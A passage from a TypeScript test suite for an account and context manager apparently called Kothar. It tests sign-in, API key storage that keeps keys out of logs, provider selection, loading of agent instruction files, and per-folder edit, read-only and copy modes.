      // Kothar's own accounts file keeps only the accounts.
      expect(existsSync(join(t.garage, 'accounts', 'fake.json')) && readFileSync(join(t.garage, 'accounts', 'fake.json'), 'utf8')).not.toContain('limits')
    })

    it('reads them back after a restart, and ignores a broken file', async () => {
      const garage = tempDir()
      const dir = accountDir(garage, 'default')
      mkdirSync(dir, { recursive: true })
      writeFileSync(join(dir, 'usage.json'), JSON.stringify({ windows: [weekly, { kind: 'nonsense' }], at: '2030-01-01T00:00:00.000Z' }))
      const t = setupAccounts(textScript, garage)
      expect(accountsOf(t.core).accounts[0]!.limits).toEqual({ windows: [{ ...weekly, at: '2030-01-01T00:00:00.000Z' }], at: '2030-01-01T00:00:00.000Z' })
      writeFileSync(join(dir, 'usage.json'), '{not json')
      expect(accountsOf(setupAccounts(textScript, garage).core).accounts[0]!.limits).toBeUndefined()
    })

    const savedBefore = (windows: object[], at = '2030-01-01T00:00:00.000Z') => {
      const garage = tempDir()
      const dir = accountDir(garage, 'default')
      mkdirSync(dir, { recursive: true })
      writeFileSync(join(dir, 'usage.json'), JSON.stringify({ windows, at }))
      return accountsOf(setupAccounts(textScript, garage).core).accounts[0]!.limits
    }

    it('drops a percent 0.6.1 kept past a newer status, and ones it can’t date beside it', () => {
      const at = '2030-01-01T00:00:00.000Z'
      const { usedFraction: _, ...bare } = weekly
      expect(savedBefore([{ ...weekly, usedFraction: 0.03, status: 'warning' }, { kind: 'short', usedFraction: 0.5 }])).toEqual({ windows: [{ ...bare, status: 'warning', at }], at })
      expect(savedBefore([{ ...bare, status: 'warning' }, { kind: 'short', usedFraction: 0.5 }])).toEqual({ windows: [{ ...bare, status: 'warning', at }], at })
      expect(savedBefore([{ ...weekly, usedFraction: 0.03, status: 'reached' }])?.windows).toEqual([{ ...bare, status: 'reached', at }])
    })

    it('keeps percents saved by an engine that always says them, and any with a time of their own', () => {
      const at = '2030-01-01T00:00:00.000Z'
      const full = { kind: 'short', usedFraction: 1, status: 'reached' }
      expect(savedBefore([full, weekly])?.windows).toEqual([{ ...full, at }, { ...weekly, at }])
      const own = { ...weekly, status: 'warning', at: '2029-12-31T00:00:00.000Z' }
      expect(savedBefore([own, { ...full, at }])?.windows).toEqual([own, { ...full, at }])
    })

    it('sends a changed percent on while the turn still runs, and the same one again not at all', async () => {
      const percent = (usedFraction: number): FakeStep => ({ type: 'usage.updated', windows: [{ ...weekly, usedFraction }] })
      const t = setupAccounts([{ type: 'turn.started' }, percent(0.4), percent(0.4), percent(0.41), { type: 'text.completed', text: 'Done.' }, { type: 'turn.completed' }])
      const chat = createChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
      await until(() => settled(t.core, chat.id) && entriesOf(t.core, chat.id).some((e) => e.type === 'turn.completed'))
      const said = t.messages.flatMap((m, i) => {
        const limits = m.type === 'accounts.updated' ? m.accounts.accounts[0]!.limits : undefined
        return limits ? [{ i, used: limits.windows[0]!.usedFraction }] : []
      })
      expect(said.map((s) => s.used)).toEqual([0.4, 0.41])
      const ended = t.messages.findIndex((m) => m.type === 'chat.entry' && m.entry.type === 'turn.completed')
      expect(said.at(-1)!.i).toBeLessThan(ended)
    })

    it('puts them on the account the turn ran on', async () => {
      const t = setupAccounts(limitsScript)
      await signIn(t)
      t.handle({ type: 'account.use', engine: 'fake', accountId: 'account' })
      const chat = createChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
      await until(() => accountsOf(t.core).accounts.some((a) => a.limits?.windows.some((w) => w.status === 'warning')))
      const [first, work] = accountsOf(t.core).accounts
      expect(first!.limits).toBeUndefined()
      expect(work!.limits?.windows).toEqual(dated(weekly, short))
      await until(() => existsSync(join(accountDir(t.garage, 'account'), 'usage.json')))
    })
  })

  it("lists the engine's own login as the default account, only for engines with accounts", async () => {
    const t = setupAccounts()
    await t.core.refreshAccounts()
    expect(t.core.accounts()).toEqual([
      {
        engine: 'fake',
        active: 'default',
        apiKeys: true,
        accounts: [{ id: 'default', kind: 'login', label: 'default@fake.test', signedIn: true }],
      },
    ])
  })

  it('signs in a new account in its own folder and keeps it across a restart', async () => {
    const t = setupAccounts()
    t.handle({ type: 'account.login', engine: 'fake' })
    expect(t.messages.at(-1)).toMatchObject({ type: 'accounts.updated', accounts: { login: {} } })
    await until(() => accountsOf(t.core).login?.url !== undefined)
    expect(() => t.handle({ type: 'account.login', engine: 'fake' })).toThrow(/already/)
    t.handle({ type: 'account.code', engine: 'fake', code: 'ok' })
    await until(() => !accountsOf(t.core).login)

    const work = { id: 'account', kind: 'login', label: 'account@fake.test', signedIn: true }
    expect(accountsOf(t.core).accounts.at(-1)).toEqual(work)
    expect(existsSync(accountDir(t.garage, 'account'))).toBe(true)
    await signIn(t)
    expect(accountsOf(t.core).accounts.map((a) => a.id)).toEqual(['default', 'account', 'account-2'])

    const reopened = setupAccounts(textScript, t.garage)
    await reopened.core.refreshAccounts()
    expect(accountsOf(reopened.core).accounts.map((a) => a.id)).toEqual(['default', 'account', 'account-2'])
  })

  it('keeps accounts saved with a name of their own working, and drops only the name', async () => {
    const garage = tempDir()
    const saved = {
      active: 'work',
      accounts: [
        { id: 'work', name: 'Work', kind: 'login', label: 'me@work.test', plan: 'Claude Max' },
        { id: 'billing', name: 'Billing', kind: 'apiKey', label: 'API key ••••abcd' },
      ],
    }
    mkdirSync(join(garage, 'accounts', 'fake', 'billing'), { recursive: true })
    mkdirSync(join(garage, 'accounts', 'fake', 'work'), { recursive: true })
    writeFileSync(join(garage, 'accounts', 'fake', 'billing', 'api-key'), 'sk-billing-abcd')
    writeFileSync(join(garage, 'accounts', 'fake.json'), JSON.stringify(saved))
    const t = setupAccounts(textScript, garage)
    expect(accountsOf(t.core).active).toBe('work')
    expect(accountsOf(t.core).accounts).toEqual([
      { id: 'default', kind: 'login' },
      { id: 'work', kind: 'login', label: 'me@work.test', plan: 'Claude Max' },
      { id: 'billing', kind: 'apiKey', label: 'API key ••••abcd' },
    ])
    // The next save writes them without the name; their folders, keys and the one in use stay.
    t.handle({ type: 'account.use', engine: 'fake', accountId: 'billing' })
    const file = JSON.parse(readFileSync(join(garage, 'accounts', 'fake.json'), 'utf8'))
    expect(file).toEqual({ active: 'billing', accounts: saved.accounts.map(({ name: _, ...rest }) => rest) })
    expect(readFileSync(join(garage, 'accounts', 'fake', 'billing', 'api-key'), 'utf8')).toBe('sk-billing-abcd')
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(t.calls[0]?.options).toMatchObject({ accountDir: accountDir(garage, 'billing'), apiKey: 'sk-billing-abcd' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
  })

  it('reports a failed sign-in, removes its folder and clears it on cancel', async () => {
    const t = setupAccounts()
    t.handle({ type: 'account.login', engine: 'fake' })
    await until(() => accountsOf(t.core).login?.url !== undefined)
    t.handle({ type: 'account.code', engine: 'fake', code: 'fail' })
    await until(() => accountsOf(t.core).login?.error !== undefined)
    expect(existsSync(accountDir(t.garage, 'account'))).toBe(false)
    t.handle({ type: 'account.cancelLogin', engine: 'fake' })
    expect(accountsOf(t.core).login).toBeUndefined()
    expect(accountsOf(t.core).accounts.map((a) => a.id)).toEqual(['default'])
  })

  it('starts sessions with the active account and switches mid-turn, for the next message', async () => {
    const t = setupAccounts(permissionScript)
    await signIn(t)
    const chat = folderChat(t)

    t.handle({ type: 'account.use', engine: 'fake', accountId: 'account' })
    expect(accountsOf(t.core).active).toBe('account')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(t.calls[0]?.options.accountDir).toBe(accountDir(t.garage, 'account'))
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    // A switch while a turn runs is taken (the header's account menu stays usable); the running turn keeps its own.
    t.handle({ type: 'account.use', engine: 'fake', accountId: 'default' })
    expect(accountsOf(t.core).active).toBe('default')
    expect(t.calls).toHaveLength(1)
    expect(() => t.handle({ type: 'account.use', engine: 'fake', accountId: 'nope' })).toThrow(/Unknown account/)
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => statusOf(t.core, chat.id) === 'idle')

    t.handle({ type: 'chat.send', chatId: chat.id, text: 'again' })
    expect(t.calls[1]?.options.accountDir).toBeUndefined()
    const reopened = setupAccounts(textScript, t.garage)
    expect(accountsOf(reopened.core).active).toBe('default')
  })

  it('removes an account: logs it out, deletes its folder and falls back to the default', async () => {
    const t = setupAccounts()
    await signIn(t)
    t.handle({ type: 'account.use', engine: 'fake', accountId: 'account' })
    expect(() => t.handle({ type: 'account.remove', engine: 'fake', accountId: 'default' })).toThrow(/default/)
    t.handle({ type: 'account.remove', engine: 'fake', accountId: 'account' })
    await until(() => accountsOf(t.core).accounts.length === 1)
    expect(t.logouts).toEqual([accountDir(t.garage, 'account')])
    expect(existsSync(accountDir(t.garage, 'account'))).toBe(false)
    expect(accountsOf(t.core).active).toBe('default')
  })

  it('rejects account messages for an engine without accounts', () => {
    const t = setupAccounts()
    expect(() => t.handle({ type: 'account.login', engine: 'plain' })).toThrow(/accounts/)
  })

  describe('API keys', () => {
    const key = 'sk-ant-test-0000-secret-1234abcd'
    const addKey = (t: ReturnType<typeof setupAccounts>, apiKey = `  ${key}\n`) =>
      t.handle({ type: 'account.addApiKey', engine: 'fake', key: apiKey })

    it('keeps the key in a 0600 file in its own folder and shows only its last 4 characters', async () => {
      const t = setupAccounts()
      addKey(t)
      const label = 'API key ••••abcd'
      const billing = { id: 'api-key', kind: 'apiKey', label, signedIn: true }
      expect(accountsOf(t.core).accounts.at(-1)).toEqual(billing)
      const keyFile = join(accountDir(t.garage, 'api-key'), 'api-key')
      expect(readFileSync(keyFile, 'utf8')).toBe(key)
      expect(statSync(keyFile).mode & 0o777).toBe(0o600)
      expect(readFileSync(join(t.garage, 'accounts', 'fake.json'), 'utf8')).not.toContain(key)
      expect(JSON.stringify([t.messages, t.replies, t.core.accounts()])).not.toContain(key)

      await t.core.refreshAccounts()
      const reopened = setupAccounts(textScript, t.garage)
      await reopened.core.refreshAccounts()
      expect(accountsOf(reopened.core).accounts.at(-1)).toEqual(billing)
    })

    it('starts sessions with the key and its folder, and never writes the key to the chat log', async () => {
      const t = setupAccounts()
      addKey(t)
      const chat = folderChat(t)
      t.handle({ type: 'account.use', engine: 'fake', accountId: 'api-key' })
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
      expect(t.calls[0]?.options).toMatchObject({ accountDir: accountDir(t.garage, 'api-key'), apiKey: key })
      await until(() => statusOf(t.core, chat.id) === 'idle')
      const log = readFileSync(join(t.garage, 'chats', chat.id, 'log.jsonl'), 'utf8')
      expect(log).not.toContain(key)
      expect(JSON.stringify(t.messages)).not.toContain(key)
    })

    it('removes a key account without signing out', async () => {
      const t = setupAccounts()
      addKey(t)
      t.handle({ type: 'account.remove', engine: 'fake', accountId: 'api-key' })
      await until(() => accountsOf(t.core).accounts.length === 1)
      expect(t.logouts).toEqual([])
      expect(existsSync(accountDir(t.garage, 'api-key'))).toBe(false)
    })

    it('rejects an empty or spaced key without echoing it, and engines without key support', () => {
      const t = setupAccounts()
      expect(() => addKey(t, '   ')).toThrow(/Paste/)
      let error = ''
      try {
        addKey(t, 'sk-ant one')
      } catch (e) {
        error = String(e)
      }
      expect(error).toMatch(/space/)
      expect(error).not.toContain('sk-ant')
      expect(accountsOf(t.core).accounts.map((a) => a.id)).toEqual(['default'])
      expect(existsSync(join(t.garage, 'accounts', 'fake', 'api-key'))).toBe(false)

      const fake = createFakeAdapter(textScript, 0)
      const noKeys: Adapter = { ...fake, id: 'nokeys', accounts: { ...fake.accounts!, apiKeys: false } }
      const plain = open(tempDir(), [noKeys], 'nokeys')
      expect(plain.core.accounts()[0]?.apiKeys).toBe(false)
      const message = { type: 'account.addApiKey', engine: 'nokeys', key } as const
      expect(() => plain.handle(message)).toThrow(/API keys/)
    })

    it('adds only API keys for an engine Kothar can sign in to only through keys (no login)', () => {
      const fake = createFakeAdapter(textScript, 0)
      const { login: _, ...rest } = fake.accounts!
      const keysOnly: Adapter = { ...fake, id: 'keysonly', accounts: { ...rest, apiKeys: true } }
      const t = open(tempDir(), [keysOnly], 'keysonly')
      expect(t.core.accounts()[0]).toMatchObject({ apiKeys: true, keysOnly: true })
      expect(() => t.handle({ type: 'account.login', engine: 'keysonly' })).toThrow(/add an API key/)
      expect(t.core.accounts()[0]?.accounts.map((a) => a.id)).toEqual(['default'])
      t.handle({ type: 'account.addApiKey', engine: 'keysonly', key: 'AIza-key-1234' })
      expect(t.core.accounts()[0]?.accounts.at(-1)).toMatchObject({ kind: 'apiKey', label: 'API key ••••1234' })
      // A plain engine with a sign-in isn't keys-only.
      expect(open(tempDir(), [fake], 'fake').core.accounts()[0]?.keysOnly).toBeUndefined()
    })
  })

  describe('providers', () => {
    // An engine that signs in to many providers and keeps its keys itself, in the account's folder.
    function setupProviders(garage = tempDir()) {
      const fake = createFakeAdapter(textScript, 0)
      const logins: { dir: string; choice?: AccountChoice }[] = []
      const keys: { dir: string; key: string; choice?: AccountChoice }[] = []
      const saved = (dir?: string) => (dir ? join(dir, 'auth.json') : '')
      const accounts: NonNullable<Adapter['accounts']> = {
        ...fake.accounts!,
        apiKeys: false,
        status: async (_machine, dir) =>
          dir && existsSync(saved(dir))
            ? { signedIn: true, label: readFileSync(saved(dir), 'utf8') }
            : { signedIn: dir === undefined },
        providers: async () => [
          { id: 'acme', name: 'Acme', methods: [{ id: 'api', label: 'API key', kind: 'apiKey' }] },
          {
            id: 'globex',
            name: 'Globex',
            methods: [
              { id: 'browser', label: 'Globex Plus', kind: 'login' },
              { id: 'key', label: 'API key', kind: 'apiKey' },
            ],
          },
        ],
        login(machine, dir, emit, choice) {
          logins.push({ dir: dir!, ...(choice && { choice }) })
          setTimeout(() => emit({ type: 'url', url: 'https://example.com/device', instructions: 'Enter code: AB-12' }), 0)
          return {
            submitCode: () => {
              writeFileSync(saved(dir!), `${choice?.provider} sign-in`)
              emit({ type: 'done' })
            },
            cancel: () => {},
          }
        },
        async addApiKey(_machine, dir, key, choice) {
          keys.push({ dir, key, ...(choice && { choice }) })
          if (key === 'sk-refused') throw new Error('Unknown provider')
          writeFileSync(saved(dir), `${choice?.provider} API key`)
        },
      }
      const adapter: Adapter = { ...fake, accounts }
      const { adapter: wrapped, calls } = recording(adapter)
      return { ...open(garage, [wrapped], 'fake'), calls, logins, keys }
    }

    it('offers the providers after a refresh, and requires one of them and one of its ways', async () => {
      const t = setupProviders()
      await t.core.refreshAccounts()
      expect(accountsOf(t.core).providers?.map((p) => p.id)).toEqual(['acme', 'globex'])
      const add = (provider?: string, method?: string) =>
        t.handle({ type: 'account.addApiKey', engine: 'fake', key: 'sk-1', provider, method })
      expect(() => add()).toThrow(/provider/)
      expect(() => add('initech')).toThrow(/provider/)
      expect(() => add('globex', 'browser')).toThrow(/how/)
      expect(() => t.handle({ type: 'account.login', engine: 'fake', provider: 'acme' })).toThrow(/how/)
      expect(t.keys).toEqual([])
    })

    it('has the engine save a key in the account folder, and starts sessions with the folder only', async () => {
      const t = setupProviders()
      await t.core.refreshAccounts()
      t.handle({ type: 'account.addApiKey', engine: 'fake', key: ' sk-acme-1 ', provider: 'acme' })
      expect(accountsOf(t.core).login).toEqual({ adding: true })
      await until(() => !accountsOf(t.core).login)
      const dir = accountDir(t.garage, 'api-key')
      expect(t.keys).toEqual([{ dir, key: 'sk-acme-1', choice: { provider: 'acme', method: 'api' } }])
      expect(existsSync(join(dir, 'api-key'))).toBe(false)
      const work = { id: 'api-key', kind: 'apiKey', label: 'acme API key', signedIn: true, provider: 'acme' }
      expect(accountsOf(t.core).accounts.at(-1)).toEqual(work)
      expect(readFileSync(join(t.garage, 'accounts', 'fake.json'), 'utf8')).not.toContain('sk-acme-1')

      const chat = folderChat(t)
      t.handle({ type: 'account.use', engine: 'fake', accountId: 'api-key' })
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
      expect(t.calls[0]?.options.accountDir).toBe(dir)
      expect(t.calls[0]?.options.apiKey).toBeUndefined()
      await until(() => statusOf(t.core, chat.id) === 'idle')

      const reopened = setupProviders(t.garage)
      await reopened.core.refreshAccounts()
      expect(accountsOf(reopened.core).accounts.at(-1)).toEqual(work)
      rmSync(join(dir, 'auth.json'))
      await reopened.core.refreshAccounts()
      expect(accountsOf(reopened.core).accounts.at(-1)?.signedIn).toBe(false)
    })

    it('shows why a key was refused and leaves no folder behind', async () => {
      const t = setupProviders()
      await t.core.refreshAccounts()
      const message = { type: 'account.addApiKey', engine: 'fake', key: 'sk-refused' } as const
      t.handle({ ...message, provider: 'globex', method: 'key' })
      await until(() => accountsOf(t.core).login?.error !== undefined)
      expect(accountsOf(t.core).login?.error).toMatch(/Unknown provider/)
      expect(existsSync(accountDir(t.garage, 'api-key'))).toBe(false)
      expect(JSON.stringify(t.messages)).not.toContain('sk-refused')
      t.handle({ type: 'account.cancelLogin', engine: 'fake' })
      expect(accountsOf(t.core).login).toBeUndefined()
    })

    it('signs in with the chosen way, showing the code to enter, and removes the account with its folder', async () => {
      const t = setupProviders()
      await t.core.refreshAccounts()
      t.handle({ type: 'account.login', engine: 'fake', provider: 'globex', method: 'browser' })
      await until(() => accountsOf(t.core).login?.url !== undefined)
      expect(accountsOf(t.core).login).toMatchObject({ url: 'https://example.com/device', instructions: 'Enter code: AB-12' })
      expect(t.logins[0]?.choice).toEqual({ provider: 'globex', method: 'browser' })
      t.handle({ type: 'account.code', engine: 'fake', code: 'ok' })
      await until(() => !accountsOf(t.core).login)
      expect(accountsOf(t.core).accounts.at(-1)).toMatchObject({ id: 'account', provider: 'globex', label: 'globex sign-in' })
      t.handle({ type: 'account.remove', engine: 'fake', accountId: 'account' })
      await until(() => accountsOf(t.core).accounts.length === 1)
      expect(existsSync(accountDir(t.garage, 'account'))).toBe(false)
    })
  })
})

describe('context', () => {
  const itemsOf = (t: ReturnType<typeof open>, chatId: string) => {
    t.handle({ type: 'context.get', chatId })
    const reply = t.replies.findLast((m) => m.type === 'chat.context')
    if (reply?.type !== 'chat.context' || reply.chatId !== chatId) throw new Error('no chat.context')
    // The items as they are; their ≈tokens are tested in tool-cost.test.ts.
    return reply.items.map(({ tokens: _, ...item }) => ({
      ...item,
      ...(item.instructions && { instructions: item.instructions.map(({ tokens: _t, ...file }) => file) }),
    }))
  }
  const sessionOf = async (t: ReturnType<typeof setup>, chatId: string) => {
    t.handle({ type: 'chat.send', chatId, text: 'hi' })
    await until(() => settled(t.core, chatId))
    return t.calls.at(-1)!.options
  }
  const instructionsOf = async (t: ReturnType<typeof setup>, chatId: string) =>
    withoutRules((await sessionOf(t, chatId)).instructions)
  const reopenWithWorker = (t: ReturnType<typeof setup>, parentId: string) => {
    t.core.close()
    const id = 'worker'
    const saved = { id, name: 'Sub', parentId, worker: true, engine: 'fake', archived: false, createdAt: at }
    mkdirSync(join(t.garage, 'chats', id), { recursive: true })
    writeFileSync(join(t.garage, 'chats', id, 'chat.json'), JSON.stringify(saved))
    return { t: setup(textScript, t.garage), workerId: id }
  }
  const folderWith = (rules: string) => {
    const dir = tempDir()
    writeFileSync(join(dir, 'AGENTS.md'), rules)
    return realpathSync(dir)
  }
  const fileWith = (text: string) => {
    const file = join(tempDir(), 'notes.md')
    writeFileSync(file, text)
    return realpathSync(file)
  }
  const add = (t: ReturnType<typeof open>, chatId: string, section: 'folders' | 'files', path: string) =>
    t.handle({ type: 'context.add', chatId, section, path })

  it("lists the global AGENTS.md, then a chat's folders and files from the top down to itself", () => {
    const t = setup(textScript)
    const repo = folderWith('REPO RULES')
    const notes = fileWith('NOTES')
    const chat = createChat(t, { name: 'App', folders: [repo], files: [notes] })
    const global = { section: 'agents', path: join(t.garage, 'AGENTS.md'), from: GLOBAL_CONTEXT, text: '' }

    expect(itemsOf(t, 'main')).toEqual([global])
    expect(itemsOf(t, chat.id)).toEqual([
      global,
      {
        section: 'folders',
        path: repo,
        from: chat.id,
        text: 'REPO RULES',
        mode: 'edit',
        instructions: [{ name: 'AGENTS.md', path: join(repo, 'AGENTS.md'), text: 'REPO RULES' }],
      },
      { section: 'files', path: notes, from: chat.id, text: 'NOTES' },
    ])
  })

  describe("a folder's CLAUDE.md and GEMINI.md", () => {
    const folderOf = (files: Record<string, string>) => {
      const dir = realpathSync(tempDir())
      for (const [name, text] of Object.entries(files)) writeFileSync(join(dir, name), text)
      return dir
    }
    const filesOf = (t: ReturnType<typeof open>, chatId: string, folder: string) =>
      itemsOf(t, chatId).find((i) => i.path === folder)?.instructions

    it('reads a CLAUDE.md when the folder has no AGENTS.md, and lists it as its own read-only item', async () => {
      const t = setup(textScript)
      const repo = folderOf({ 'CLAUDE.md': 'CLAUDE RULES' })
      const chat = createChat(t, { name: 'App', folders: [repo] })
      expect(filesOf(t, chat.id, repo)).toEqual([{ name: 'CLAUDE.md', path: join(repo, 'CLAUDE.md'), text: 'CLAUDE RULES' }])
      expect(await instructionsOf(t, chat.id)).toBe('CLAUDE RULES')
    })

    it('reads AGENTS.md, then CLAUDE.md, then GEMINI.md, each once, and lists none when there are none', async () => {
      const t = setup(textScript)
      const repo = folderOf({ 'GEMINI.md': 'GEMINI RULES', 'CLAUDE.md': 'CLAUDE RULES', 'AGENTS.md': 'AGENTS RULES' })
      const bare = folderOf({ 'README.md': 'not instructions' })
      const chat = createChat(t, { name: 'App', folders: [repo, bare] })
      expect(filesOf(t, chat.id, repo)?.map((f) => f.name)).toEqual(['AGENTS.md', 'CLAUDE.md', 'GEMINI.md'])
      expect(filesOf(t, chat.id, bare)).toEqual([])
      expect(await instructionsOf(t, chat.id)).toBe('AGENTS RULES\n\nCLAUDE RULES\n\nGEMINI RULES')
    })

    it('reads a CLAUDE.md that links to, or copies, the AGENTS.md only once, and says which it matches', async () => {
      const t = setup(textScript)
      const linked = folderOf({ 'AGENTS.md': 'SHARED RULES' })
      symlinkSync('AGENTS.md', join(linked, 'CLAUDE.md'))
      const copied = folderOf({ 'AGENTS.md': 'COPIED RULES', 'CLAUDE.md': 'COPIED RULES', 'GEMINI.md': 'COPIED RULES' })
      const chat = createChat(t, { name: 'App', folders: [linked, copied] })
      expect(filesOf(t, chat.id, linked)?.[1]).toEqual({ name: 'CLAUDE.md', path: join(linked, 'CLAUDE.md'), text: '', sameAs: 'AGENTS.md' })
      expect(filesOf(t, chat.id, copied)?.map((f) => f.sameAs)).toEqual([undefined, 'AGENTS.md', 'AGENTS.md'])
      expect(await instructionsOf(t, chat.id)).toBe('SHARED RULES\n\nCOPIED RULES')
    })

    it('reads CLAUDE.local.md, .cursorrules and the Cursor rules that apply always, after the rest', async () => {
      const t = setup(textScript)
      const repo = folderOf({ 'CLAUDE.md': 'CLAUDE RULES', 'CLAUDE.local.md': 'MY LOCAL RULES', '.cursorrules': 'CURSOR RULES' })
      mkdirSync(join(repo, '.cursor', 'rules'), { recursive: true })
      writeFileSync(join(repo, '.cursor', 'rules', 'b-base.mdc'), '---\ndescription: base\nalwaysApply: true\n---\nALWAYS RULE\n')
      writeFileSync(join(repo, '.cursor', 'rules', 'a-react.mdc'), '---\nglobs: "**/*.tsx"\nalwaysApply: false\n---\nONLY FOR TSX\n')
      writeFileSync(join(repo, '.cursor', 'rules', 'notes.md'), 'NOT A RULE')
      const chat = createChat(t, { name: 'App', folders: [repo] })
      expect(filesOf(t, chat.id, repo)?.map((f) => f.name)).toEqual(['CLAUDE.md', 'CLAUDE.local.md', '.cursorrules', '.cursor/rules/b-base.mdc'])
      expect(await instructionsOf(t, chat.id)).toBe('CLAUDE RULES\n\nMY LOCAL RULES\n\nCURSOR RULES\n\nALWAYS RULE')
    })

    it('reads edits fresh, for the chat and the subagents below it', async () => {
      const first = setup(textScript)
      const repo = folderOf({ 'AGENTS.md': 'AGENTS RULES', 'CLAUDE.md': 'CLAUDE RULES' })
      const app = createChat(first, { name: 'App', folders: [repo] })
      expect(await instructionsOf(first, app.id)).toBe('AGENTS RULES\n\nCLAUDE RULES')
      writeFileSync(join(repo, 'CLAUDE.md'), 'NEW CLAUDE RULES')
      expect(await instructionsOf(first, app.id)).toBe('AGENTS RULES\n\nNEW CLAUDE RULES')
      const { t, workerId } = reopenWithWorker(first, app.id)
      expect(filesOf(t, workerId, repo)?.map((f) => f.name)).toEqual(['AGENTS.md', 'CLAUDE.md'])
    })
  })

  it("injects items global first, after the instructions an extension's own chat gets", async () => {
    const t = setup(textScript)
    const repo = folderWith('REPO RULES')
    const notes = fileWith('NOTES\n')
    expect(await instructionsOf(t, 'main')).toBe(MAIN.instructions)
    t.handle({ type: 'instructions.write', text: 'GLOBAL RULES' })
    const chat = createChat(t, { name: 'App', folders: [repo], files: [notes] })
    const other = createChat(t, { name: 'Other' })

    const file = `<file path="${notes}">\nNOTES\n</file>`
    expect(await instructionsOf(t, chat.id)).toBe(['GLOBAL RULES', 'REPO RULES', file].join('\n\n'))
    expect(await instructionsOf(t, 'main')).toBe(`${MAIN.instructions}\n\nGLOBAL RULES`)
    expect(await instructionsOf(t, other.id)).toBe('GLOBAL RULES')
    expect(itemsOf(t, 'main').map((item) => item.text)).toEqual(['GLOBAL RULES'])
  })

  it("runs in its space's work folder, with every folder from the space down as an extra", async () => {
    const first = setup(textScript)
    const [a, b] = [folderWith(''), folderWith('')]
    const work = join(first.garage, 'work')
    const plain = createChat(first, { name: 'Plain' })
    expect(await sessionOf(first, plain.id)).toMatchObject({ cwd: join(work, plain.id) })
    expect(first.calls.at(-1)?.options).not.toHaveProperty('extraDirs')
    const app = createChat(first, { name: 'App', folders: [a, b] })
    expect(await sessionOf(first, app.id)).toMatchObject({ cwd: join(work, app.id), extraDirs: [a, b] })

    const { t, workerId } = reopenWithWorker(first, app.id)
    expect(await sessionOf(t, workerId)).toMatchObject({ cwd: join(work, app.id), extraDirs: [a, b] })
    expect(await sessionOf(t, 'main')).toMatchObject({ cwd: join(work, 'scratch') })
  })

  it('gives each folder that is not git a mode, Edit in place by default, kept in chat.json and taken by subagents', async () => {
    const first = setup(textScript)
    const [docs, ref] = [folderWith(''), folderWith('')]
    const app = createChat(first, { name: 'App', folders: [docs, ref] })
    expect(itemsOf(first, app.id).filter((i) => i.section === 'folders').map((i) => i.mode)).toEqual(['edit', 'edit'])
    first.handle({ type: 'context.folderMode', chatId: app.id, path: ref, mode: 'readOnly' })
    expect(JSON.parse(readFileSync(chatFile(first, app.id), 'utf8')).folderModes).toEqual({ [ref]: 'readOnly' })
    const options = await sessionOf(first, app.id)
    expect(options.sandbox?.writable).toEqual([join(first.garage, 'work', app.id), docs])
    expect(options.instructions).toContain(`${FOLDER_RULES}\n- ${docs}: Edit in place. Write in it directly.\n- ${ref}: Read only.`)
    expect(() => first.handle({ type: 'context.folderMode', chatId: app.id, path: ref, mode: 'nope' as 'edit' })).toThrow(
      'Unknown folder mode',
    )

    const { t, workerId } = reopenWithWorker(first, app.id)
    expect(itemsOf(t, workerId).filter((i) => i.section === 'folders').map((i) => i.mode)).toEqual(['edit', 'readOnly'])
    t.handle({ type: 'context.folderMode', chatId: workerId, path: docs, mode: 'readOnly' })
    await sessionOf(t, workerId)
    // The worker's own session is the first; its report then wakes the space.
    expect(t.calls[0]?.options.sandbox?.writable).toEqual([join(t.garage, 'work', app.id)])
    expect(itemsOf(t, app.id).find((i) => i.path === docs)?.mode).toBe('edit')

    t.handle({ type: 'context.remove', chatId: app.id, section: 'folders', path: ref })
    expect(JSON.parse(readFileSync(chatFile(t, app.id), 'utf8')).folderModes).toEqual({})
  })

  it('copies a folder set to Work on a copy before the session, points the agent there, and copies changes back', async () => {
    const t = setup(textScript)
    const docs = folderWith('')
    writeFileSync(join(docs, 'a.md'), 'A')
    const app = createChat(t, { name: 'App', folders: [docs] })
    t.handle({ type: 'context.folderMode', chatId: app.id, path: docs, mode: 'copy' })
    const copy = join(t.garage, 'work', app.id, basename(docs))
    const options = await sessionOf(t, app.id)
    expect(readFileSync(join(copy, 'a.md'), 'utf8')).toBe('A')
    expect(options.extraDirs ?? []).not.toContain(docs)
    expect(options.instructions).toContain(`- ${docs}: Work on a copy. Write only in your copy at ${copy};`)
    expect(itemsOf(t, app.id).find((i) => i.path === docs)).toMatchObject({ mode: 'copy', copy })

    writeFileSync(join(copy, 'a.md'), 'A2')
    const answer = async (message: Parameters<typeof t.handle>[0]) => {
      const before = t.replies.length
      t.handle(message)
      await until(() => t.replies.slice(before).some((r) => r.type === 'context.copyChanges'))
      return t.replies.slice(before).find((r) => r.type === 'context.copyChanges')
    }
    expect(await answer({ type: 'context.copyChanges', chatId: app.id, path: docs })).toEqual({
      type: 'context.copyChanges',
      chatId: app.id,
      path: docs,
      changes: [{ path: 'a.md', kind: 'changed' }],
    })
    expect(await answer({ type: 'context.copyBack', chatId: app.id, path: docs, files: ['a.md'] })).toMatchObject({
      changes: [],
      copied: 1,
    })
    expect(readFileSync(join(docs, 'a.md'), 'utf8')).toBe('A2')

    t.handle({ type: 'context.folderMode', chatId: app.id, path: docs, mode: 'edit' })
    expect(await answer({ type: 'context.copyChanges', chatId: app.id, path: docs })).toMatchObject({
      error: expect.stringContaining('set to Work on a copy'),
    })
  })

  it("keeps git folders on their checkout and never lets a folder holding Kothar's data be written", () => {
    const t = setup(textScript)
    const repo = folderWith('')
    mkdirSync(join(repo, '.git'))
    const inside = join(t.garage, 'notes')
    mkdirSync(inside)
    const app = createChat(t, { name: 'App', folders: [repo, inside] })
    const [git, held] = itemsOf(t, app.id).filter((i) => i.section === 'folders')
    expect(git).toMatchObject({ git: true })
    expect(git).not.toHaveProperty('mode')
    expect(held).toMatchObject({ mode: 'edit', blocked: expect.stringMatching(/^inside Kothar's main folder \(.+\)$/) })
